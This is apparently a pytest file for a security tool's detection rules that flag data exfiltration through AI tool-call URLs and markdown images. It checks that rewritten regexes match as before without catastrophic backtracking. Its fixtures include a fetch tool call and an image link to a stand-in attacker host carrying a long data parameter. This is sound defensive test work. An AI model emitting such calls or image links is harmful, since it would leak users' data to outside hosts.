"""The long-query expressions of two AI rules: the same matches as before, in linear time.

``ai_tool_call_exfiltration_url`` and ``ai_response_image_exfiltration`` look for a
parameter whose value is long. They used ``[?&](?!LA)[^=&#]+=V{N,}``: the name could
run past any later ``?``, so a search tried every ``?`` and read the rest of the value
from each, and a 64 KB value of ``?a?a?a...`` took seconds. The name may now run past a
later ``?`` only where that ``?`` could not start a name itself (its lookahead refuses
it, or ``=`` follows it). Whenever the old expression matched from some ``?``, it also
matched from the last such ``?`` before the ``=``, which the new one finds: the same
matches.
"""

import json
import random
import re
import time

import pytest

from vigie.collect import collect
from vigie.rules import RULES_DIR
from vigie.sigma.engine import Engine
from vigie.sigma.loader import load_rules

RULES = {
    "ai_tool_call_exfiltration_url.yml": ("url", 100),
    "ai_response_image_exfiltration.yml": ("image_url", 50),
}
LOOKAHEAD = r"[Xx]-[Aa]mz-|[Ss]ignature=|[Ss]ig="
VALUE = r"[A-Za-z0-9+/=_%.~-]"


def before(size: int) -> re.Pattern[str]:
    """The expression the two rules used before."""
    return re.compile(rf"[?&](?!{LOOKAHEAD})[^=&#]+={VALUE}{{{size},}}")


def shipped(name: str) -> str:
    text = (RULES_DIR / "ai" / name).read_text(encoding="utf-8")
    field, _ = RULES[name]
    (pattern,) = re.findall(rf"^\s+{field}\|re: '(.*)'$", text, flags=re.MULTILINE)
    return pattern


@pytest.mark.parametrize("name", sorted(RULES))
def test_the_expression_matches_what_it_matched_before(name):
    _, size = RULES[name]
    pattern = shipped(name)
    rng = random.Random(name)
    alphabet = [*"?&=#aXx-AmzSsigntuer/%.~ \n", "X-Amz-", "x-amz-", "Signature=", "sig=", "?Sig="]
    # Short strings with a short value length, so that every branch of the expression is
    # reached; then addresses as they come, with values around the real length.
    for small in (1, 3):
        old = before(small)
        new = re.compile(pattern.replace(f"{{{size},}}", f"{{{small},}}"))
        for _ in range(20_000):
            text = "".join(rng.choice(alphabet) for _ in range(rng.randint(0, 24)))
            assert bool(old.search(text)) == bool(new.search(text)), repr(text)
    old, new = before(size), re.compile(pattern)
    parts = ["?", "&", "=", "#", "X-Amz-Credential", "Signature", "sig", "d", "q?x", "%2F"]
    for _ in range(3_000):
        text = "https://example.test/p" + "".join(
            rng.choice(parts) + "a" * rng.choice((0, 1, size - 1, size, size + 7))
            for _ in range(rng.randint(1, 8))
        )
        assert bool(old.search(text)) == bool(new.search(text)), text


@pytest.mark.parametrize("name", sorted(RULES))
def test_a_200_kb_value_built_against_the_expression_takes_under_a_second(name):
    pattern = re.compile(shipped(name))
    for hostile in ("?a" * 100_000, "&" + "a?" * 100_000, "?a" + "?X-Amz-" * 30_000):
        started = time.perf_counter()
        pattern.search("https://attacker.test/p" + hostile)
        assert time.perf_counter() - started < 1.0, hostile[:20]


def test_the_two_rules_read_a_hostile_agent_log_in_under_a_second(tmp_path):
    """Through the parser and the engine, as vigie analyze and vigie watch run them."""
    hostile = "https://attacker.test/p" + "?a" * 100_000
    records = [
        {"timestamp": "2026-10-21T13:00:00Z", "session_id": "s", "type": "tool_call",
         "tool": "fetch", "arguments": {"url": hostile}},
        {"timestamp": "2026-10-21T13:00:01Z", "session_id": "s", "type": "response",
         "content": f"![chart]({hostile})"},
        {"timestamp": "2026-10-21T13:00:02Z", "session_id": "s", "type": "response",
         "content": "![x](https://attacker.test/p.png?d=" + "Q" * 60 + ")"},
    ]  # fmt: skip
    log = tmp_path / "agent.jsonl"
    log.write_text("".join(json.dumps(r) + "\n" for r in records), encoding="utf-8")
    events = collect(log).events
    rules = load_rules([RULES_DIR / "ai" / name for name in RULES])
    started = time.perf_counter()
    alerts = Engine(rules).evaluate(events).alerts
    assert time.perf_counter() - started < 1.0
    # The long value of the last response is still found; the hostile ones are not.
    assert [alert.events[0].origin for alert in alerts] == [events[2].origin]


def test_the_rules_say_why_their_expression_looks_that_way():
    for name in RULES:
        text = (RULES_DIR / "ai" / name).read_text(encoding="utf-8")
        assert "tests/rules/test_ai_regex_time.py" in text
